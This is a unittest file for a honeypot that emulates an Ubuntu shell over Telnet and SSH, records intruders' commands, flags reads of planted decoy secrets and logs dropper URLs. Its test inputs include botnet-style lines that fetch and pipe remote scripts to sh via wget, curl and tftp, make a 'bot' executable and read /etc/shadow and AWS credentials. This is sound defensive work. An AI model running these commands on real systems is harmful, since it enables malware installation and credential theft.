"""The pretend Linux box behind Telnet and SSH: what a visitor gets after a login that works.

The shell itself is checked as a pure function (nothing runs, nothing is fetched, every visitor has their
own disk), then through a real Telnet connection and a real paramiko client against the real listeners."""
import asyncio
import os
import re
import socket
import tempfile
import time
import unittest

import paramiko

from uninvited import linuxshell as L
from uninvited.listeners import TelnetListener
from uninvited.ssh_pot import SshPot


def box(user="root", peer="198.51.100.9", via="telnet"):
    s = L.Session(user=user, peer=peer, via=via)
    s.cwd = s.home
    return s


def out(cmd, sess=None):
    return L.shell(cmd, sess or box())["out"]


def _source():
    with open(L.__file__, encoding="utf-8") as fh:
        return fh.read()


class LoginPolicyTests(unittest.TestCase):
    def test_the_usual_passwords_get_a_shell_and_nothing_else_does(self):
        self.assertTrue(L.accept("root", "123456", 1))
        self.assertTrue(L.accept("admin", "admin", 1))
        self.assertTrue(L.accept("pi", "raspberry", 1))
        self.assertFalse(L.accept("root", "Xk39!notcommon", 1))
        self.assertFalse(L.accept("nobody", "Xk39!notcommon", 5))
        self.assertFalse(L.accept("root", "", 5))

    def test_root_and_admin_are_let_in_on_the_third_try(self):
        self.assertFalse(L.accept("root", "Xk39!notcommon", 2))
        self.assertTrue(L.accept("root", "Xk39!notcommon", 3))
        self.assertTrue(L.accept("admin", "whatever", 3))

    def test_the_login_lands_in_a_safe_account_name(self):
        self.assertEqual(L.shell_user("Admin"), "root")
        self.assertEqual(L.shell_user("pi"), "pi")
        self.assertEqual(L.shell_user("../../etc;rm"), "etcrm")
        self.assertEqual(L.shell_user(""), "root")


class MachineTests(unittest.TestCase):
    def test_it_is_one_consistent_machine(self):
        self.assertIn("5.15.0-91-generic", out("uname -a"))
        self.assertEqual(out("hostname").strip(), "mail")
        self.assertEqual(out("whoami").strip(), "root")
        self.assertIn("uid=0(root)", out("id"))
        self.assertIn("Ubuntu 22.04.5", out("cat /etc/os-release"))
        self.assertIn("10.20.4.12", out("ifconfig"))
        self.assertIn("Xeon", out("cat /proc/cpuinfo"))
        self.assertIn("nginx", out("ps aux"))
        self.assertIn("Mem:", out("free -m"))

    def test_chains_pipes_redirects_and_quotes(self):
        self.assertEqual(out("echo a; echo b").split(), ["a", "b"])
        self.assertEqual(out("false && echo no || echo yes").strip(), "yes")
        self.assertEqual(out("cat /etc/passwd | grep ^root | head -1").count("root"), 3)
        self.assertEqual(out("echo 'a  b' \"c d\"").strip(), "a  b c d")
        s = box()
        out("echo hello > /tmp/n.txt", s)
        self.assertEqual(out("cat /tmp/n.txt", s), "hello\n")
        out("echo more >> /tmp/n.txt", s)
        self.assertEqual(out("cat /tmp/n.txt", s), "hello\nmore\n")
        self.assertEqual(out("whoami 2>/dev/null").strip(), "root")

    def test_what_the_botnet_scripts_send(self):
        s = box()
        self.assertTrue(out("enable", s).startswith("enable .\nenable :\n"))      # bash lists its builtins; it does not stay silent
        self.assertIn("command not found", out("system", s))
        self.assertIn("ECCHI: applet not found", out("/bin/busybox ECCHI", s))
        self.assertEqual(out("echo -e '\\x41\\x42'", s), "AB\n")
        self.assertIn("model name", out("cat /proc/cpuinfo | grep name | head -1", s))

    def test_unknown_commands_and_missing_tools_read_like_ubuntu(self):
        self.assertEqual(out("frobnicate"), "frobnicate: command not found\n")
        self.assertIn("apt install gcc", out("gcc"))
        self.assertIn("No such file", out("cat /nope"))

    def test_directories_files_and_cd(self):
        s = box()
        self.assertIn("backup.sh", out("ls", s))
        self.assertIn(".aws", out("ls -a", s))
        out("cd /var/www/app", s)
        self.assertEqual(out("pwd", s), "/var/www/app\n")
        self.assertIn("requirements.txt", out("ls", s))
        self.assertEqual(s.prompt(), "root@mail:/var/www/app# ")
        out("cd ~", s)
        self.assertEqual(s.prompt(), "root@mail:~# ")
        self.assertIn("No such file", out("cd /nowhere", s))
        self.assertIn(".env", out("find / -name '.env'"))
        self.assertTrue(re.search(r"^-rw", out("ls -l /root/notes.txt"), re.M))

    def test_an_ordinary_user_cannot_read_what_root_can(self):
        u = box("ubuntu", via="ssh")
        self.assertIn("Permission denied", out("cat /etc/shadow", u))
        self.assertIn("Permission denied", out("cd /root", u))
        self.assertIn("Permission denied", out("echo x > /etc/x", u))
        self.assertIn("root:$6$", out("sudo cat /etc/shadow", u))              # sudo is open, on purpose
        self.assertEqual(u.user, "ubuntu")                                       # and sudo did not change who they are
        self.assertIn("SSH_CLIENT", out("env", u))


class DecoyFileTests(unittest.TestCase):
    def test_the_planted_secrets_are_flagged_when_read(self):
        s = box()
        for cmd in ("cat /root/.aws/credentials", "cat /var/www/app/.env", "cat /root/backup.sh", "cat /root/.bash_history",
                    "cat /etc/postfix/sasl_passwd", "cat /opt/app/config.yml"):
            self.assertTrue(L.shell(cmd, s)["honey"], cmd)
        self.assertFalse(L.shell("cat /etc/hostname", s)["honey"])

    def test_the_private_key_looks_like_one_and_is_stable(self):
        key = out("cat /root/.ssh/id_rsa")
        self.assertTrue(key.startswith("-----BEGIN OPENSSH " + "PRIVATE KEY-----\n"))
        self.assertTrue(key.rstrip().endswith("-----END OPENSSH PRIVATE KEY-----"))
        self.assertGreater(len(key), 1500)
        self.assertEqual(key, out("cat /root/.ssh/id_rsa"))

    def test_the_database_login_matches_the_windows_decoy_so_reuse_links_the_two(self):
        from uninvited import winshell
        self.assertEqual(L.DB_PASSWORD, winshell.DB_PASSWORD)
        self.assertIn(winshell.DB_PASSWORD, out("cat /var/www/app/.env"))

    def test_no_secret_is_written_whole_in_the_source(self):
        src = _source()
        for secret in (L.AWS_ID, L.AWS_SECRET, L.PAY_KEY, L.SMTP_PASSWORD, L.BACKUP_PASSWORD):
            self.assertNotIn(secret, src)
        self.assertNotRegex(src, r"AKIA[0-9A-Z]{16}")
        self.assertNotRegex(src, r"sk_live_[0-9A-Za-z]{10}")


class DownloadTests(unittest.TestCase):
    def test_a_download_prints_a_transcript_and_leaves_a_file_of_the_right_size(self):
        s = box()
        text = out("cd /tmp && wget http://203.0.113.9/x86.bin", s)
        self.assertIn("200 OK", text)
        self.assertIn("saved [", text)
        size = int(re.search(r"saved \[(\d+)/", text).group(1))
        self.assertIn(str(size), out("ls -l /tmp", s))
        self.assertEqual(s.downloads, ["http://203.0.113.9/x86.bin"])

    def test_a_binary_needs_chmod_and_then_runs_without_a_word(self):
        s = box()
        out("cd /tmp; wget http://203.0.113.9/bot -O bot", s)
        self.assertIn("Permission denied", out("./bot", s))
        out("chmod 777 bot", s)
        self.assertEqual(out("./bot", s), "")

    def test_curl_and_tftp_and_busybox_forms(self):
        s = box()
        out("cd /tmp; curl -O http://203.0.113.9/a.sh", s)
        out("busybox tftp -g -r b.bin 203.0.113.9", s)
        self.assertIn("a.sh", out("ls", s))
        self.assertIn("b.bin", out("ls", s))
        self.assertEqual(out("curl http://203.0.113.9/x | sh", s), "")

    def test_a_script_the_visitor_wrote_runs_inside_the_pretend_box_only(self):
        s = box()
        out("echo 'whoami; hostname' > /tmp/s.sh", s)
        self.assertEqual(out("sh /tmp/s.sh", s).split(), ["root", "mail"])

    def test_nothing_is_ever_fetched_or_run(self):
        src = _source()
        for banned in ("import socket", "import subprocess", "import os", "urllib", "requests", "os.system", "eval(", "exec("):
            self.assertNotIn(banned, src)


class BoundsTests(unittest.TestCase):
    def test_output_input_files_and_commands_are_capped(self):
        s = box()
        self.assertLessEqual(len(out("cat /proc/cpuinfo; " * 20, s)), L.MAX_OUTPUT)
        self.assertLessEqual(len(L.shell("echo " + "a" * 5000, s)["cmd"]), L.MAX_LINE)
        for i in range(60):
            out(f"echo x > /tmp/f{i}", s)
        self.assertLessEqual(len(s.files), L.MAX_FILES)
        s.commands = L.MAX_COMMANDS                        # stage97: no silent lockout, the shell answers and reports its count
        step = L.shell("whoami", s)
        self.assertEqual(step["out"], "root\n")
        self.assertFalse(s.closed)
        self.assertEqual(step["count"], L.MAX_COMMANDS + 1)

    def test_deep_script_recursion_stops(self):
        s = box()
        out("echo 'sh /tmp/r.sh' > /tmp/r.sh", s)
        self.assertEqual(out("sh /tmp/r.sh", s), "")

    def test_one_visitors_files_are_not_anothers_and_come_back_within_the_hour(self):
        L.SESSIONS.items.clear()
        a = L.SESSIONS.get("198.51.100.1", "root", "ftp", 1000.0)      # stage97: Telnet is a different (embedded) machine now
        L.shell("echo mine > /tmp/m", a)
        b = L.SESSIONS.get("198.51.100.2", "root", "ftp", 1000.0)
        self.assertIn("No such file", L.shell("cat /tmp/m", b)["out"])
        again = L.SESSIONS.get("198.51.100.1", "root", "ssh", 2000.0)
        self.assertEqual(L.shell("cat /tmp/m", again)["out"], "mine\n")
        later = L.SESSIONS.get("198.51.100.1", "root", "ssh", 2000.0 + L.SESSION_TTL + 1)
        self.assertIn("No such file", L.shell("cat /tmp/m", later)["out"])

    def test_it_never_raises_on_hostile_lines(self):
        s = box()
        for line in ("'", '"', "((((", "$(", "`", "> >>", "| | |", "&&&&", ";;;;", "cd", "ls -", "cat -", "head -n", "grep", "find -name",
                     "\x00\xff", "echo $", "wget", "curl", "chmod", "cp", "mv a", "export =", "!!", "echo \\x", "sudo", "su - ", "x" * 3000):
            self.assertIsInstance(L.shell(line, s)["out"], str)


class TelnetSessionTests(unittest.IsolatedAsyncioTestCase):
    async def test_a_weak_login_opens_a_shell_and_each_command_is_recorded(self):
        L.SESSIONS.items.clear()
        knocks = []

        async def emit(k):
            knocks.append(k)

        listener = TelnetListener({"port": 0, "banner": "\r\nUbuntu 22.04.5 LTS\r\n"}, emit, asyncio.Semaphore(10))
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        camera = [p for p in L.EMBEDDED if p.name == "hisi-ipcam"]      # stage97: Telnet answers as an embedded device; pin which one
        self.addCleanup(setattr, L, "EMBEDDED", L.EMBEDDED)
        L.EMBEDDED = camera
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)

            async def until(marker, secs=5):
                buf = b""
                end = time.time() + secs
                while marker not in buf and time.time() < end:
                    buf += await asyncio.wait_for(reader.read(4096), secs)
                return buf

            await until(b"login: ")
            writer.write(b"root\r\n")
            await until(b"Password: ")
            writer.write(b"123456\r\n")
            welcome = await until(b"# ", 8)
            self.assertIn(b"Welcome to HiLinux.", welcome)
            writer.write(b"cd /tmp; wget http://45.9.20.30/m.sh; cat /mnt/mtd/Config/Account1\r\n")
            body = await until(b"# ")
            self.assertIn(b"100% |", body)
            self.assertIn(b'"Password"', body)
            self.assertIn(b"\r\n", body)
            writer.write(b"exit\r\n")
            await asyncio.sleep(0.3)
            writer.close()
        finally:
            server.close()
        login = knocks[0]
        self.assertEqual((login.username, login.password), ("root", "123456"))
        self.assertEqual(login.detail["login"], "accepted")
        cmd = [k for k in knocks if k.detail.get("shell")]
        self.assertTrue(cmd)
        self.assertTrue(cmd[0].detail["shell"][0]["honey"])
        self.assertEqual([d.url for d in cmd[0].droppers], ["http://45.9.20.30/m.sh"])

    async def test_a_bad_login_still_fails_three_times(self):
        L.SESSIONS.items.clear()
        knocks = []

        async def emit(k):
            knocks.append(k)

        listener = TelnetListener({"port": 0}, emit, asyncio.Semaphore(10))
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            data = b""
            for attempt in range(2):                      # the third try would be let in for root
                writer.write(b"nobody\r\nXk39!rare\r\n")
                await asyncio.sleep(1.3)
                data += await asyncio.wait_for(reader.read(4096), 3)
            self.assertIn(b"Login incorrect", data)
            writer.close()
        finally:
            server.close()
        self.assertTrue(all(not k.detail.get("login") for k in knocks))


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


class SshSessionTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        L.SESSIONS.items.clear()
        self.knocks: asyncio.Queue = asyncio.Queue()
        self.port = free_port()
        self.pot = SshPot("127.0.0.1", self.port, os.path.join(tempfile.mkdtemp(), "host_key"), "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10",
                          self.knocks.put, asyncio.get_running_loop(), shell=True)
        self.pot.start()

    async def asyncTearDown(self):
        self.pot.stop()

    def client(self, user, password):
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect("127.0.0.1", port=self.port, username=user, password=password, allow_agent=False, look_for_keys=False, timeout=10)
        return c

    async def drain(self):
        got = []
        await asyncio.sleep(0.3)
        while not self.knocks.empty():
            got.append(self.knocks.get_nowait())
        return got

    async def test_exec_runs_one_command_and_returns_its_output(self):
        def go():
            c = self.client("root", "123456")
            try:
                _, so, _ = c.exec_command("uname -a; cat /etc/hostname")
                return so.read().decode(), so.channel.recv_exit_status()
            finally:
                c.close()
        text, status = await asyncio.get_running_loop().run_in_executor(None, go)
        self.assertIn("5.15.0-91-generic", text)
        self.assertTrue(text.rstrip().endswith("mail"))
        self.assertEqual(status, 0)
        got = await self.drain()
        self.assertTrue(any(k.detail.get("login") == "accepted" for k in got))
        self.assertTrue(any(k.detail.get("shell") and k.detail["shell"][0]["cmd"].startswith("uname") for k in got))

    async def test_an_interactive_shell_echoes_prompts_and_ends_on_exit(self):
        def go():
            c = self.client("admin", "admin")
            try:
                chan = c.invoke_shell()
                chan.settimeout(8)
                buf = b""
                while b"# " not in buf:
                    buf += chan.recv(4096)
                chan.send("whoami\r")
                while buf.count(b"# ") < 2:
                    buf += chan.recv(4096)
                chan.send("exit\r")
                end = time.time() + 5
                while time.time() < end:
                    try:
                        if not chan.recv(4096):
                            break
                    except TimeoutError:
                        break
                return buf.decode()
            finally:
                c.close()
        text = await asyncio.get_running_loop().run_in_executor(None, go)
        self.assertIn("Welcome to Ubuntu", text)
        self.assertIn("whoami", text)                  # echoed back, as a terminal does
        self.assertIn("\r\nroot\r\n", text)
        self.assertIn("root@mail:~# ", text)

    async def test_a_login_that_is_not_a_known_one_still_fails(self):
        def go():
            try:
                self.client("root", "Xk39!rare-password")
            except paramiko.AuthenticationException:
                return "failed"
            return "in"
        self.assertEqual(await asyncio.get_running_loop().run_in_executor(None, go), "failed")

    async def test_with_the_shell_switched_off_every_login_fails(self):
        self.pot.shell = False

        def go():
            try:
                self.client("root", "123456")
            except paramiko.AuthenticationException:
                return "failed"
            return "in"
        self.assertEqual(await asyncio.get_running_loop().run_in_executor(None, go), "failed")


if __name__ == "__main__":
    unittest.main()
